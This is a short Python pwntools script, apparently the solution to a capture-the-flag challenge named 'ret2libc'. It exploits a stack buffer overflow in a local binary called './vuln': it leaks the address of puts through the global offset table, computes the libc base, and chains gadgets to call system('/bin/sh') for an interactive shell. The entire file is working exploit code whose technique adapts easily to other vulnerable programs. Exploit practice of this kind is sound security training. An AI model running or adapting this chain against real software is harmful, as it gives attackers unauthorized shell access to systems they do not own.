#!/usr/bin/env python3
"""
solve.py — Challenge 03: ret2libc
Two-stage ROP: leak puts → compute libc base → system('/bin/sh')
"""

from pwn import *

BINARY = './vuln'
LIBC   = '/lib/x86_64-linux-gnu/libc.so.6'

elf    = ELF(BINARY, checksec=False)
libc   = ELF(LIBC,   checksec=False)
rop    = ROP(elf)

context.binary    = elf
context.log_level = 'info'

OFFSET = 72   # 64 (buf) + 8 (saved RBP)

# ── Gadgets ────────────────────────────────────────────────────────────────
pop_rdi    = rop.find_gadget(['pop rdi', 'ret'])[0]
ret_gadget = rop.find_gadget(['ret'])[0]

log.info(f"pop rdi; ret  @ {hex(pop_rdi)}")
log.info(f"ret           @ {hex(ret_gadget)}")

# ── Stage 1: Leak libc via puts(got[puts]) ─────────────────────────────────
def stage1(p) -> int:
    chain  = b'A' * OFFSET
    chain += p64(ret_gadget)           # 16-byte stack alignment
    chain += p64(pop_rdi)
    chain += p64(elf.got['puts'])      # arg0: &got[puts]
    chain += p64(elf.plt['puts'])      # call puts → print got[puts]
    chain += p64(elf.sym['main'])      # return to main for stage 2

    p.sendafter(b'> ', chain)

    # puts prints 6–8 bytes of the libc address then a newline
    leak = u64(p.recvline().strip().ljust(8, b'\x00'))
    log.success(f"puts leak     @ {hex(leak)}")

    libc_base = leak - libc.sym['puts']
    log.success(f"libc base     @ {hex(libc_base)}")
    return libc_base

# ── Stage 2: system('/bin/sh') ─────────────────────────────────────────────
def stage2(p, libc_base: int):
    libc.address = libc_base

    bin_sh   = next(libc.search(b'/bin/sh\x00'))
    system   = libc.sym['system']
    log.info(f"/bin/sh       @ {hex(bin_sh)}")
    log.info(f"system()      @ {hex(system)}")

    chain  = b'A' * OFFSET
    chain += p64(ret_gadget)           # alignment
    chain += p64(pop_rdi)
    chain += p64(bin_sh)
    chain += p64(system)

    p.sendafter(b'> ', chain)

# ── Main ───────────────────────────────────────────────────────────────────
def exploit():
    p = process(BINARY)

    libc_base = stage1(p)
    stage2(p, libc_base)

    p.interactive()

if __name__ == '__main__':
    exploit()
